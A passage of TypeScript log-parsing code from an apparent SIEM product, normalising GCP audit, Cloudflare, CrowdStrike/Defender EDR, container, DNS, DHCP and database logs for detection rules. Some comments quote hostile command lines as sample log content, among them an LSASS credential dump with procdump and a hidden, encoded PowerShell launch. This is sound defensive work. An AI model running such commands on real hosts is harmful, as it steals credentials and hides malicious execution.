      return tgts.length ? { targetUser: tgts.join(",") } : undefined;
    })(),
    rawLine: JSON.stringify(obj),
    parserUsed: "azure",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 23. GCP Cloud Audit Logs
// ══════════════════════════════════════════════════════════════════════════════

// Cloud Armor and Firewall Rules Logging state their verdict outside protoPayload.
// Without reading it, a WAF block and a firewall DENY are indistinguishable from
// the allowed traffic beside them — the single thing those logs exist to record.
export function _gcpVerdict(obj: any): string | undefined {
  const disp = obj?.jsonPayload?.disposition;                       // firewall rules logging
  if (typeof disp === "string") {
    if (/^denied$/i.test(disp)) return "block";
    if (/^allowed$/i.test(disp)) return "allow";
  }
  const armor = obj?.jsonPayload?.enforcedSecurityPolicy?.outcome;  // cloud armor
  if (typeof armor === "string") {
    if (/^(?:deny|denied)$/i.test(armor)) return "block";
    if (/^(?:accept|allow|allowed)$/i.test(armor)) return "allow";
  }
  return undefined;
}

export function parseGCPAuditLog(obj: any): NormalizedLog | null {
  if (!obj.protoPayload?.methodName && !obj.logName) return null;

  // GCP ships every service's telemetry through one Cloud Logging envelope, so
  // this generic audit reader matches essentially all of it — and it sits ~44k
  // lines ahead of the service-specific parsers written for the same records.
  // Every one of those parsers was therefore dead for its own vendor's traffic.
  // Same structural shadowing already fixed in parseAzureLog; the same fix
  // applies. These gates are narrow (a service name in methodName, or a Cloud
  // IDS threat finding), so deferring adds fidelity and can never steal a
  // record the generic reader should have kept.
  {
    const specific = parseGoogleCloudIDSJson(obj)
      ?? parseGCPArtifactRegistryJson(obj)
      ?? parseGCPBeyondCorpJson(obj);
    if (specific) return specific;
  }

  const payload = obj.protoPayload || {};
  const isError = payload.status?.code !== 0 && payload.status?.code !== undefined;

  // GCP Cloud Logging maps Stackdriver severities to a fixed scale. Honor
  // the explicit obj.severity when present — it's the canonical Logging
  // signal and was previously ignored, so every Cloud Audit Log entry
  // (even ERROR / CRITICAL ones) scored as `info` because payload.status
  // is rarely set on audit events.
  const sev = String(obj.severity ?? "").toLowerCase();
  const levelFromSev: "error" | "warn" | "info" =
      sev === "error" || sev === "critical" || sev === "alert" || sev === "emergency" ? "error"
    : sev === "warning" ? "warn"
    : "info";
  const gcpDenied = _gcpVerdict(obj) === "block";
  const level: "error" | "warn" | "info" =
      gcpDenied ? "warn"
    : levelFromSev === "error" ? "error"
    : isError ? "warn"
    : levelFromSev;

  // Surface the request-body markers the GCP detection rules pivot on. message
  // otherwise carries only methodName + status, so rules matching
  // `message contains allUsers` (public GCS bucket / BigQuery dataset exposure) or
  // `auditLogConfigs` (audit logging disabled) could never fire — those tokens live in
  // protoPayload.request, which was captured only in rawLine (not evaluated by the
  // correlation engine). Emit compact markers so the AND-ed rule condition matches.
  const reqStr = payload.request ? JSON.stringify(payload.request) : "";
  const method = String(payload.methodName || "");
  const reqMarkers: string[] = [];
  if (/"(?:allUsers|allAuthenticatedUsers)"/.test(reqStr)) reqMarkers.push("allUsers");
  if (/auditLogConfigs|auditConfigs/.test(reqStr)) reqMarkers.push("auditLogConfigs");
  // Primitive IAM role grant (owner/editor) — the role string lives in
  // request.policy.bindings[].role, never in methodName, so the SetIamPolicy
  // privilege-escalation rule could not fire without this marker.
  if (/SetIamPolicy/i.test(method)) {
    if (/"roles\/owner"/.test(reqStr)) reqMarkers.push("roles/owner");
    if (/"roles\/editor"/.test(reqStr)) reqMarkers.push("roles/editor");
  }
  // Firewall opened to the internet — sourceRanges 0.0.0.0/0 (or ::/0) on an
  // ingress allow rule. Surface the CIDR + "allowed" so the firewall rule matches.
  if (/firewalls\.(insert|patch)/i.test(method)) {
    if (/"0\.0\.0\.0\/0"/.test(reqStr)) reqMarkers.push("0.0.0.0/0");
    if (/"::\/0"/.test(reqStr)) reqMarkers.push("::/0");
    if (/"allowed"|"INGRESS"/.test(reqStr)) reqMarkers.push("allowed");
  }
  // Service-account impersonation — the iamcredentials token-mint methods ARE the
  // signal; surface a "service-account" token so the impersonation rule fires.
  if (/generateAccessToken|generateIdToken|signBlob|signJwt/i.test(method)) {
    reqMarkers.push("service-account");
  }

  return {
    timestamp: obj.timestamp ? vendorTime(obj.timestamp) : new Date(),
    source: payload.serviceName || "gcp",
    level,
    category: /iam|login|auth|policy/i.test(payload.methodName || "") ? "authentication" : "cloud",
    // A VPC FLOW log has no protoPayload at all, so the audit template above
    // rendered an empty string — an event with no message is unsearchable and
    // unreadable in the UI. Fall back to the flow tuple, then to the log name.
    message: ((): string => {
      // A Cloud Armor / LB request log has no methodName, so the message collapsed
      // to the bare log id ("requests") — no verdict, no policy, no URL, nothing to
      // read or match on.
      const v = _gcpVerdict(obj);
      const pol = obj?.jsonPayload?.enforcedSecurityPolicy?.name
               || obj?.jsonPayload?.rule_details?.reference;
      if (v && (obj?.httpRequest || obj?.jsonPayload?.enforcedSecurityPolicy || obj?.jsonPayload?.disposition)) {
        return [v.toUpperCase(),
                obj?.httpRequest?.requestMethod || "",
                obj?.httpRequest?.requestUrl || "",
                obj?.httpRequest?.status ? `status=${obj.httpRequest.status}` : "",
                pol ? `policy=${pol}` : "",
               ].filter(Boolean).join(" ").trim();
      }
      return (`${payload.methodName || ""} ${isError ? `FAILED: ${payload.status?.message || ""}` : ""}${reqMarkers.length ? " " + reqMarkers.join(" ") : ""}`.trim())
      || (obj.jsonPayload?.connection
            ? `vpc-flow ${obj.jsonPayload.connection.src_ip ?? "?"}:${obj.jsonPayload.connection.src_port ?? "?"}`
              + ` -> ${obj.jsonPayload.connection.dest_ip ?? "?"}:${obj.jsonPayload.connection.dest_port ?? "?"}`
              + `${obj.jsonPayload.connection.protocol != null ? ` proto=${obj.jsonPayload.connection.protocol}` : ""}`
            : "")
      || (String(obj.logName ?? "gcp event").split("/").pop() ?? "gcp event");
    })(),
    // VPC Flow Logs (compute.googleapis.com/vpc_flows) carry the tuple in
    // jsonPayload.connection instead of protoPayload.
    // Load-balancer / Cloud Armor request logs put the client on httpRequest.remoteIp,
    // not requestMetadata.callerIp — so a WAF block arrived with no source IP at all
    // and could not be pivoted to the attacking host.
    sourceIp: safeIp(payload.requestMetadata?.callerIp
      || obj.jsonPayload?.connection?.src_ip
      || obj.httpRequest?.remoteIp),
    destinationIp: safeIp(obj.jsonPayload?.connection?.dest_ip),
    port: safePort(obj.jsonPayload?.connection?.dest_port),
    user: safeUser(payload.authenticationInfo?.principalEmail),
    // Surface methodName so detection rules can pivot on the canonical
    // GCP operation (SetIamPolicy / DeleteKey / TestIamPermissions /
    // etc.) instead of grepping the message column.
    // Two GCP log types state a DENY/ALLOW verdict outside protoPayload, and both
    // were ignored — so a Cloud Armor WAF block and a firewall DENY came out
    // byte-identical to the allowed request beside them, with nothing on `action`
    // or `level` to tell them apart. Firewall Rules Logging puts it in
    // jsonPayload.disposition (ALLOWED/DENIED); Cloud Armor puts it in
    // jsonPayload.enforcedSecurityPolicy.outcome (ACCEPT/DENY) on the load-balancer
    // request log.
    // `?? payload.methodName` used to fill the verdict column with the
    // OPERATION when GCP stated no verdict — `storage.buckets.setIamPolicy`
    // as an `action`. An operation is not a verdict: grouping by action for a
    // GCP project returned thousands of distinct method names instead of
    // allow/deny, and an IAM change that was *denied* read the same as one
    // that succeeded. Nothing depended on it — the shipped rules that key
    // GCP operations match the message text, and the only rule keying
    // `action` matches `^(block|quarantine)` — so the operation moves to a
    // typed field, where it is more pivotable than it ever was as free text.
    // …but the column must not simply empty, either: an audit record DOES
    // carry a real authorization decision, in two places nothing was reading.
    // `authorizationInfo[].granted` is GCP's own answer to "was this caller
    // permitted", and `status.code` says whether the call was refused
    // (7 PERMISSION_DENIED) or completed. Both are verdicts the record states;
    // the method name never was. So a DENIED IAM change and a successful one
    // are finally distinguishable on `action`, which is what the fallback
    // made impossible.
    action: _gcpVerdict(obj)
      ?? (Array.isArray(payload.authorizationInfo) && payload.authorizationInfo.length
            ? (payload.authorizationInfo.some((a: any) => a?.granted) ? "allow" : "deny")
            : payload.status?.code !== undefined && payload.status?.code !== 0 ? "deny"
            : payload.methodName ? "allow"
            : undefined),
    fields: {
      ...(payload.methodName ? { operation: String(payload.methodName).slice(0, 128) } : {}),
      // The resource is the OBJECT of the action — which bucket, which key,
      // which service account — and it was dropped entirely, so a record
      // saying an IAM policy was rewritten did not say on what.
      ...(payload.resourceName ? { targetObject: String(payload.resourceName).slice(0, 256) } : {}),
      // `cloud_service`, not `cloudService`. The ExNorm ingest list for
      // `cloud.service.name` reads `cloud_service`; `cloudService` is in that
      // field's ALIASES, which the query side resolves and the ingest pick does
      // not — so this write reached `labels.cloudService` and never the column,
      // and it made one concept two `fields.*` spellings once the cloud
      // backfill began writing the other (invariant 3el).
      ...(payload.serviceName ? { cloud_service: String(payload.serviceName).slice(0, 96) } : {}),
      ...(obj?.resource?.labels?.project_id
        ? { accountId: String(obj.resource.labels.project_id).slice(0, 64) } : {}),
      // `authorizationInfo[].granted` is GCP's own statement of whether the
      // caller was permitted — the nearest thing to an outcome an audit record
      // carries, and it was read by nothing.
      ...(Array.isArray(payload.authorizationInfo) && payload.authorizationInfo.length
        ? { outcome: payload.authorizationInfo.some((a: any) => a?.granted) ? "success" : "failure" }
        : {}),
    },
    rawLine: JSON.stringify(obj),
    parserUsed: "gcp",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 24. Cloudflare WAF / Firewall Events
// ══════════════════════════════════════════════════════════════════════════════

export function parseCloudflare(obj: any): NormalizedLog | null {
  // Require Cloudflare-specific fields: uppercase Action/ClientIP plus at least one
  // Cloudflare-exclusive field to avoid false-positive matches on Zscaler/O365 logs
  if (!obj.ClientIP && !obj.Action) return null;
  if (!obj.EdgeStartTimestamp && !obj.ClientRequestMethod && !obj.ClientRequestHost &&
      !obj.EdgeResponseStatus && !obj.RayID && !obj.CacheCacheStatus) return null;

  return {
    // `EdgeStartTimestamp` comes in TWO formats depending on how Logpush is
    // configured: nanoseconds since epoch, or an RFC3339 string. Only the
    // nanosecond form was handled, and `"2026-06-30T18:00:00Z" / 1000000` is
    // NaN — so every RFC3339-configured Cloudflare deployment produced an
    // Invalid Date, which the post-parse clamp then replaced with INGEST time.
    // The event's own time was sitting in the record and was silently swapped
    // for the moment it happened to arrive, which moves it into a different
    // correlation window and a different retention bucket.
    timestamp: (() => {
      const e = obj.EdgeStartTimestamp;
      if (typeof e === "number") return vendorTime(e / 1000000);
      if (typeof e === "string") {
        const d = /^\d+$/.test(e) ? vendorTime(Number(e) / 1000000) : vendorTime(e);
        if (!isNaN(d.getTime())) return d;
      }
      return obj.Datetime ? vendorTime(obj.Datetime) : new Date();
    })(),
    source: "cloudflare",
    level: obj.Action === "block" || obj.Action === "challenge" ? "warn" : "info",
    category: obj.Source === "waf" ? "waf" : "cdn",
    // ClientRequestURI carries the path AND the query string; only
    // ClientRequestPath was read, so the query — where SQLi / XSS / traversal
    // actually appear, and the reason the WAF fired — was discarded. With a
    // URI-only field selection (a common Logpush config) the request was lost
    // entirely. Prefer the URI and fall back to the path.
    message: `${obj.Action || ""} ${obj.ClientRequestMethod || ""} ${obj.ClientRequestHost || ""}${
      obj.ClientRequestURI || obj.ClientRequestPath || ""} from ${obj.ClientIP || ""}${
      obj.RuleID ? ` rule=${obj.RuleID}` : ""}${
      obj.EdgeResponseStatus ? ` status=${obj.EdgeResponseStatus}` : ""}`,
    sourceIp: safeIp(obj.ClientIP),
    // HTTP-request datasets carry no Action field: use the WAF verdict when
    // meaningful ("unknown" = WAF not engaged). The REQUEST METHOD used to be
    // the last resort here, and it is not a verdict — `action=GET` said the
    // request was permitted when nothing had decided anything. It moves to the
    // column that means it, below, which is also where it was MISSING: this
    // record stated `ClientRequestMethod: "GET"` and nothing read it, so when
    // the action column stopped accepting a method the value had nowhere left
    // to be.
    action: obj.Action
      ?? (obj.WAFAction && obj.WAFAction !== "unknown" ? obj.WAFAction : undefined),
    ...(typeof obj.ClientRequestMethod === "string" && /^[A-Za-z]{3,10}$/.test(obj.ClientRequestMethod)
      ? { fields: { httpMethod: obj.ClientRequestMethod.toUpperCase() } } : {}),
    protocol: "http",
    rawLine: JSON.stringify(obj),
    parserUsed: "cloudflare",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 25-26. CrowdStrike Falcon / Microsoft Defender JSON
// ══════════════════════════════════════════════════════════════════════════════

export function parseEDRJson(obj: any): NormalizedLog | null {
  // CrowdStrike
  if (obj.metadata?.eventType || obj.event?.DetectName) {
    // parseCrowdStrikeFalconJson understands the Streaming API's own fields —
    // PatternDispositionDescription (the PREVENTION VERDICT) and Tactic/Technique.
    // This generic branch sits ~46,000 lines earlier in source order and claimed
    // every DetectionSummaryEvent first, emitting no `action` at all: nothing
    // distinguished "Prevention, process killed." from a detect-only alert on an
    // unmitigated host, so every triage rule and SOAR playbook that branches on
    // blocked-vs-not could not fire.
    const fal = parseCrowdStrikeFalconJson(obj);
    if (fal) return fal;
    const evt = obj.event || obj;
    const csIocs: string[] = [];
    if (typeof evt.SHA256String === "string" && /^[0-9a-f]{64}$/i.test(evt.SHA256String)) csIocs.push(`sha256:${evt.SHA256String.toLowerCase()}`);
    if (typeof evt.SHA1String === "string" && /^[0-9a-f]{40}$/i.test(evt.SHA1String)) csIocs.push(`sha1:${evt.SHA1String.toLowerCase()}`);
    if (typeof evt.MD5String === "string" && /^[0-9a-f]{32}$/i.test(evt.MD5String)) csIocs.push(`md5:${evt.MD5String.toLowerCase()}`);
    return {
      // metadata.eventCreationTime is EPOCH MILLISECONDS in the Streaming API
      // (ProcessStartTime is seconds); multiplying ms by 1000 filed events in
      // the year ~58000. Scale by magnitude.
      timestamp: evt.ProcessStartTime ? vendorTime(evt.ProcessStartTime * 1000) :
                 obj.metadata?.eventCreationTime
                   ? vendorTime(obj.metadata.eventCreationTime > 1e12 ? obj.metadata.eventCreationTime : obj.metadata.eventCreationTime * 1000)
                   : new Date(),
      source: "crowdstrike",
      level: evt.Severity >= 4 ? "error" : evt.Severity >= 2 ? "warn" : "info",
      category: "edr",
      // The message was the detection NAME alone — "Credential Access via OS
      // Credential Dumping" — while `CommandLine` carried what actually ran:
      // `procdump64.exe -ma lsass.exe out.dmp`. Detection rules resolve
      // `message`, so the tool name every credential-dumping rule matches on
      // was invisible to them, and "Credential Dumping Tool Detected" was dark
      // on a record whose command line names the tool outright.
      message: [evt.DetectName || evt.DetectDescription || JSON.stringify(evt).substring(0, 300),
                evt.CommandLine ? `cmd="${String(evt.CommandLine).substring(0, 400)}"` : "",
                evt.FileName && !evt.CommandLine ? `file="${evt.FileName}"` : "",
                evt.ParentBaseFileName ? `parent=${evt.ParentBaseFileName}` : "",
               ].filter(Boolean).join(" "),
      sourceIp: safeIp(evt.LocalIP || evt.ExternalIP),
      user: safeUser(evt.UserName),
      hostname: evt.ComputerName || evt.MachineName,
      fields: {
        ...(evt.CommandLine ? { commandLine: String(evt.CommandLine).slice(0, 500) } : {}),
        ...(evt.FileName ? { fileName: String(evt.FileName).slice(0, 300) } : {}),
        ...(evt.SeverityName ? { vendorSeverity: String(evt.SeverityName).slice(0, 16) } : {}),
        ...(evt.Tactic ? { mitreTactic: String(evt.Tactic).slice(0, 100) } : {}),
      },
      iocs: csIocs.length > 0 ? csIocs : undefined,
      rawLine: JSON.stringify(obj),
      parserUsed: "crowdstrike",
    };
  }

  // Microsoft Defender / M365
  // Bare obj.Severity matched every alerting JSON. Demand a Defender-
  // distinctive field (AlertId, AzureTenantId, MachineId/DeviceId,
  // alertProductName, IncidentId). Also accept the MDE Advanced Hunting
  // telemetry shape (DeviceName + ActionType — DeviceNetworkEvents /
  // DeviceProcessEvents / DeviceFileEvents exports all carry both).
  // A bare `IncidentId` is not a Defender marker — Microsoft 365 DLP
  // (Operation=DlpRuleMatch) carries one too, and this parser sits earlier, so
  // every DLP rule match was claimed as an EDR alert: policy name, matched rule,
  // sensitive-information type and count, sender, recipient and subject all
  // discarded to a raw JSON dump. Require it alongside an actual Defender field,
  // and never claim a record that names a Purview/DLP operation.
  const isDlpRecord = typeof obj.Operation === "string" && /^Dlp/i.test(obj.Operation);
  // …and a bare `DeviceId` is not a Defender marker either: every MDM, EDR and
  // device-control product emits one. It claimed a Matrix42 Empirum UEM record
  // and a CrowdStrike Falcon Device Control USB event — a competitor's blocked
  // USB insertion reported as a Microsoft Defender alert. Pair it, as `IncidentId`
  // already is.
  // …and a bare `AlertId` is the same mistake once more: it is the most generic
  // alert identifier in the industry. It claimed a Varonis DatAlert record — an
  // insider-threat model firing on a service account touching 4,210 payroll
  // files — and reported it as a Microsoft Defender alert with the message left
  // as a raw JSON dump. Pair it, exactly as DeviceId and IncidentId already are.
  // MachineName/MachineIp belong in the pairing list: they are WDATP SIEM-API
  // alert fields (the shape smoke test #21 encodes), and MachineName is already
  // accepted as a Defender signal by the IncidentId clause below. Without them
  // the pairing rejected genuine Defender ATP alerts, not just impostors.
  if (!isDlpRecord && ((obj.AlertId && (obj.AzureTenantId || obj.MachineId || obj.ComputerDnsName
        || obj.DetectionSource || obj.ThreatFamilyName || obj.alertProductName
        || obj.AlertTime || obj.MachineGroup || obj.RbacGroupName
        || obj.MachineName || obj.MachineIp))
      || obj.AzureTenantId || obj.MachineId
      || (obj.DeviceId && (obj.AzureTenantId || obj.ActionType || obj.alertProductName
                           || obj.ThreatFamilyName || obj.DetectionSource || obj.MachineGroup))
      || obj.alertProductName
      // `IncidentId + (ViolatedRuleName|PolicyName)` is a LITERAL SUPERSET of
      // the Trellix DLP gate, and this parser runs first — so every Trellix DLP
      // incident was reported as a Microsoft Defender alert and the Trellix
      // branch was dead. Defender's own DLP records name a Microsoft workload;
      // Trellix's name their own detection date and user.
      || (obj.IncidentId && !obj.DetectionDate
          && (obj.ViolatedRuleName || obj.PolicyName || obj.MachineName || obj.DeviceName || obj.Severity))
      || (obj.Category === "Malware" && (obj.MachineName || obj.DeviceName))
      || (obj.DeviceName && obj.ActionType))) {
    // Defender/MDE Severity is the enum Informational|Low|Medium|High — NOT a syslog
    // severity. normalizeLevel only special-cases "high" (→warn) and lets Medium/Low fall
    // through to "info", so a Medium EDR alert was tagged identically to a routine info log
    // (under-triage). Map the enum explicitly, like the sibling SentinelOne path.
    const dsev = String(obj.Severity ?? "").toLowerCase();
    // The alerts API nests the artefacts under `Evidence[]` — capital E, a
    // different spelling and a different shape from the advanced-hunting columns
    // read below. The alert "Suspicious credential dumping via LSASS access"
    // carries Evidence[{fileName:"procdump64.exe"}], and the message was the
    // title alone. "LSASS Process Memory Accessed" (critical) needs BOTH `lsass`
    // and a dumping indicator — its alternation lists `\bprocdump` — so the rule
    // had one half of its evidence in the title and the other half in a nested
    // array no rule can read.
    const defEvidence: any[] = Array.isArray(obj.Evidence) ? obj.Evidence
      : Array.isArray(obj.evidence) ? obj.evidence : [];
    const defEvFile = defEvidence.find((e: any) => typeof e?.fileName === "string"
      && e.fileName.trim())?.fileName;
    const defEvCmd = defEvidence.find((e: any) => typeof e?.processCommandLine === "string"
      && e.processCommandLine.trim())?.processCommandLine;
    const defenderLevel: "error" | "warn" | "info" | "debug" =
        dsev === "high" ? "error"
      : dsev === "medium" ? "warn"
      : dsev === "low" || dsev === "informational" || dsev === "info" ? "info"
      : normalizeLevel(obj.Severity || "medium");
    return {
      timestamp: obj.CreatedDateTime || obj.Timestamp ? vendorTime(obj.CreatedDateTime || obj.Timestamp) : new Date(),
      source: "defender",
      level: defenderLevel,
      category: "edr",
      // Advanced-hunting rows carry the process that actually RAN in FileName +
      // ProcessCommandLine; the old message used InitiatingProcessFileName (the
      // parent) and never mentioned the command line at all — so the single most
      // valuable EDR field, and the one nearly every process-execution rule matches
      // on, was absent from the searchable text.
      //
      // …but `Title || (…command line…)` picks ONE. The alerts API sends both,
      // so the alert literally titled "Suspicious PowerShell command line" —
      // carrying ProcessCommandLine="powershell.exe -nop -w hidden -enc SQBFAFgA"
      // — reduced to its title and showed no command line at all. Every shipped
      // rule condition but a handful reads `message`, so "Encoded PowerShell
      // Execution", which matches on `-enc`, was dark against the one alert
      // named after it. Compose, do not choose.
      message: [obj.Title || obj.Description || obj.AlertName || obj.ActionType || "",
                obj.Title || obj.Description || obj.AlertName ? (obj.ActionType ?? "") : "",
                obj.FileName || obj.InitiatingProcessFileName || defEvFile || "",
                obj.ProcessCommandLine || obj.InitiatingProcessCommandLine || defEvCmd || "",
                obj.InitiatingProcessFileName && obj.FileName ? `parent=${obj.InitiatingProcessFileName}` : "",
                obj.RemoteIP ? `→ ${obj.RemoteIP}:${obj.RemotePort ?? ""}` : "",
               ].filter(Boolean).join(" ").trim()
        || JSON.stringify(obj).substring(0, 300),
      // An inbound DeviceNetworkEvents row is the REMOTE end connecting in (defenderNetworkEnds.ts).
      sourceIp: safeIp(obj.MachineIp || obj.DeviceIp || obj.SourceIP || obj.sourceIPAddress || defenderNetworkEnds(obj).src),
      destinationIp: safeIp(defenderNetworkEnds(obj).dst),
      port: safePort(defenderNetworkEnds(obj).port),
      protocol: safeProto(obj.Protocol),
      // The ALERTS api nests the account under `RelatedUser` — the
      // advanced-hunting spellings above are the only ones that were read, so
      // an alert whose whole subject is a credential-dumping attempt reached
      // storage with an empty user column while the record named the account.
      user: safeUser(obj.UserName || obj.UserPrincipalName || obj.InitiatingProcessAccountName
        || obj.AccountName
        || (obj.RelatedUser?.userName
              ? (obj.RelatedUser.domainName
                   ? `${obj.RelatedUser.domainName}\\${obj.RelatedUser.userName}`
                   : obj.RelatedUser.userName)
              : undefined)),
      // …and `ComputerDnsName` is the alerts API's capitalisation. Only the
      // lower-case spelling was matched, so the machine was dropped too: an
      // alert with neither user nor host cannot be assigned to anyone.
      hostname: obj.MachineName || obj.DeviceName || obj.ComputerDnsName || obj.computerDnsName,
      action: obj.ActionType,
      fields: {
        ...(obj.AlertId ? { detectionId: String(obj.AlertId).slice(0, 64) } : {}),
        ...(obj.Category ? { findingType: String(obj.Category).slice(0, 64) } : {}),
        ...(obj.Severity ? { vendorSeverity: String(obj.Severity).slice(0, 16) } : {}),
        ...(obj.Status ? { outcome: String(obj.Status).slice(0, 32) } : {}),
        ...(obj.DetectionSource ? { detectionSource: String(obj.DetectionSource).slice(0, 64) } : {}),
      },
      iocs: extractHashIocs(JSON.stringify(obj)),
      rawLine: JSON.stringify(obj),
      parserUsed: "defender",
    };
  }

  return null;
}

// ══════════════════════════════════════════════════════════════════════════════
// 27. Docker / Kubernetes container logs
// ══════════════════════════════════════════════════════════════════════════════

export function parseContainerLog(obj: any): NormalizedLog | null {
  // Docker JSON log driver: {"log":"message\n","stream":"stdout","time":"2026-..."}
  if (obj.log && obj.stream) {
    const logBody = (obj.log || "").trim();
    return {
      timestamp: obj.time ? vendorTime(obj.time) : new Date(),
      source: "docker",
      level: obj.stream === "stderr" ? "warn" : "info",
      category: "container",
      message: logBody,
      sourceIp: safeIp(extractIPs(logBody)[0]),
      hostname: obj.attrs?.tag || obj.container_name,
      rawLine: JSON.stringify(obj),
      parserUsed: "docker",
    };
  }

  // Kubernetes structured: {"ts":"...","level":"info","msg":"...","pod":"..."}
  // Require a k8s marker (pod/container/node) AND a logging shape
  // (msg/message/log/ts/timestamp) — bare {node:{id:x}} matches Rancher
  // / OpenShift / generic infra JSON.
  const hasK8sMarker = obj.pod || obj.container || obj.node;
  const hasLogShape = obj.msg || obj.message || obj.log || obj.ts || obj.timestamp || obj.level;
  if (hasK8sMarker && hasLogShape) {
    return {
      timestamp: obj.ts || obj.timestamp ? vendorTime(obj.ts || obj.timestamp) : new Date(),
      source: `k8s/${obj.namespace || "default"}`,
      level: normalizeLevel(obj.level || "info"),
      category: "container",
      message: obj.msg || obj.message || JSON.stringify(obj).substring(0, 300),
      hostname: obj.pod || obj.node,
      application: obj.container,
      rawLine: JSON.stringify(obj),
      parserUsed: "kubernetes",
    };
  }

  return null;
}

// ══════════════════════════════════════════════════════════════════════════════
// 28. DNS server logs (BIND / Unbound)
// ══════════════════════════════════════════════════════════════════════════════

export function parseDNSLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // BIND query log: client @0x... 10.0.0.1#12345 (evil.com): query: evil.com IN A
  const bind = line.match(/client.*?(\d+\.\d+\.\d+\.\d+)#(\d+)\s+\(([^)]+)\):\s+query:\s+(\S+)\s+IN\s+(\S+)/);
  if (bind) {
    // "09-Aug-2026 14:22:31.847" — BIND's own stamp; events filed at ingest
    // time before, which breaks DNS-tunnel timeline reconstruction.
    const bts = line.match(/^(\d{2})-(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)-(\d{4})\s+(\d{2}):(\d{2}):(\d{2})(?:\.(\d{1,3}))?/);
    const btsMs = bts ? Date.UTC(+bts[3], "JanFebMarAprMayJunJulAugSepOctNovDec".indexOf(bts[2]) / 3, +bts[1], +bts[4], +bts[5], +bts[6], +(bts[7] ?? 0)) : NaN;
    return {
      timestamp: isNaN(btsMs) ? new Date() : vendorTime(btsMs),
      source: "dns-bind",
      level: "info",
      category: "dns",
      message: `DNS query: ${bind[4]} ${bind[5]} from ${bind[1]}`,
      sourceIp: safeIp(bind[1]),
      port: safePort(parseInt(bind[2])),
      protocol: "dns",
      rawLine: line,
      parserUsed: "dns",
    };
  }

  // dnsmasq: "dnsmasq[812]: query[A] evil.example from 10.0.0.1"
  const dm = line.match(/dnsmasq(?:-dhcp)?\[\d+\]:\s+(query|reply|cached|forwarded|config)\[?(\w+)?\]?\s+(\S+)\s+(?:from|to|is)\s+(\S+)/);
  if (dm) {
    const bsdTs = line.match(/^(\w{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})\s/);
    const clientIp = dm[1] === "query" ? dm[4] : undefined;
    return {
      timestamp: (bsdTs ? _parseRfc3164Utc(bsdTs[1]) : null) ?? new Date(),
      source: "dnsmasq",
      level: "info",
      category: "dns",
      message: `DNS ${dm[1]}${dm[2] ? `[${dm[2]}]` : ""}: ${dm[3]}${dm[1] === "query" ? ` from ${dm[4]}` : ` -> ${dm[4]}`}`,
      sourceIp: safeIp(clientIp),
      hostname: bsdTs ? line.split(/\s+/)[3] : undefined,
      protocol: "dns",
      rawLine: line,
      parserUsed: "dnsmasq",
    };
  }

  // Unbound: [timestamp] unbound[pid]: info: 10.0.0.1 evil.com. A IN
  const unbound = line.match(/(\d+\.\d+\.\d+\.\d+)\s+(\S+\.)\s+(A|AAAA|MX|TXT|CNAME|NS|SOA|SRV|PTR)\s+IN/);
  if (unbound) {
    return {
      timestamp: new Date(),
      source: "dns-unbound",
      level: "info",
      category: "dns",
      message: `DNS query: ${unbound[2]} ${unbound[3]} from ${unbound[1]}`,
      sourceIp: safeIp(unbound[1]),
      protocol: "dns",
      rawLine: line,
      parserUsed: "dns",
    };
  }

  return null;
}

// ══════════════════════════════════════════════════════════════════════════════
// 29. DHCP server logs
// ══════════════════════════════════════════════════════════════════════════════

export function parseDHCPLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // ISC DHCPD: DHCPACK on 10.0.0.1 to 00:11:22:33:44:55 (hostname) via eth0
  const m = line.match(/DHCP(ACK|OFFER|REQUEST|DISCOVER|RELEASE|NAK)\s+(?:on|for|from)?\s*(\S+)(?:\s+to\s+(\S+))?/i);
  if (!m) return null;

  // The CLIENT MAC is the only stable identity in a DHCP transaction — the IP is
  // what is being negotiated, so it is absent or meaningless on DISCOVER. It is
  // also the entity a starvation detector must count: the attack is "hundreds of
  // DISTINCT spoofed MACs draining the pool", and with no MAC extracted a
  // uniqueField:"src_mac" rule resolved every candidate to "" and could never
  // fire. Both wire shapes carry it — "DISCOVER from <mac>" and "ACK on <ip> to
  // <mac>" — so read it positionally from either.
  const MAC_RE = /^(?:[0-9a-f]{2}:){5}[0-9a-f]{2}$/i;
  const clientMac = [m[2], m[3]].find((t) => t && MAC_RE.test(t))
    ?? line.match(/\b(?:[0-9a-f]{2}:){5}[0-9a-f]{2}\b/i)?.[0];

  // Only a HOST address may become sourceIp. The old fallback scanned the whole
  // line for any IP, which on a starvation line ("network 10.0.0.0/24: no free
  // leases") returned the NETWORK address — every client then collapsed into one
  // bogus source, and the field was plainly wrong data besides. Keep the
  // whole-line fallback (RELEASE/other verbs put the address elsewhere) but mask
  // the subnet clauses first so a network/CIDR can never be mistaken for a host.
  const IPV4_RE = /^\d{1,3}(?:\.\d{1,3}){3}$/;
  const hostScope = line
    .replace(/\bnetwork\s+\d{1,3}(?:\.\d{1,3}){3}(?:\/\d{1,2})?/gi, " ")
    .replace(/\b\d{1,3}(?:\.\d{1,3}){3}\/\d{1,2}\b/g, " ");
  const leasedIp = IPV4_RE.test(m[2]) ? m[2] : extractIPs(hostScope)[0];

  return {
    timestamp: new Date(),
    source: "dhcp",
    level: m[1] === "NAK" ? "warn" : "info",
    category: "dhcp",
    message: line,
    sourceIp: safeIp(leasedIp),
    action: m[1].toLowerCase(),
    rawLine: line,
    parserUsed: "dhcp",
    ...(clientMac ? { fields: { src_mac: clientMac.toLowerCase() } } : {}),
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 30. PostgreSQL / MySQL audit/slow query logs
// ══════════════════════════════════════════════════════════════════════════════

export function parseDatabaseLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // PostgreSQL: 2026-03-20 08:15:22.123 UTC [1234] [user@db] LOG: statement: SELECT ...
  // The "user@db" token is optional — connection-establishment messages
  // ('connection received: host=…') are logged BEFORE the session
  // authenticates, so there is no role yet.
  const pg = line.match(/^(\d{4}-\d{2}-\d{2}\s+\d{2}:\d{2}:\d{2}[\.\d]*\s+\S+)\s+\[(\d+)\]\s+(?:(\S+)\s+)?(LOG|ERROR|WARNING|FATAL|PANIC):\s+(.*)/);
  if (pg) {
    const msg = pg[5];
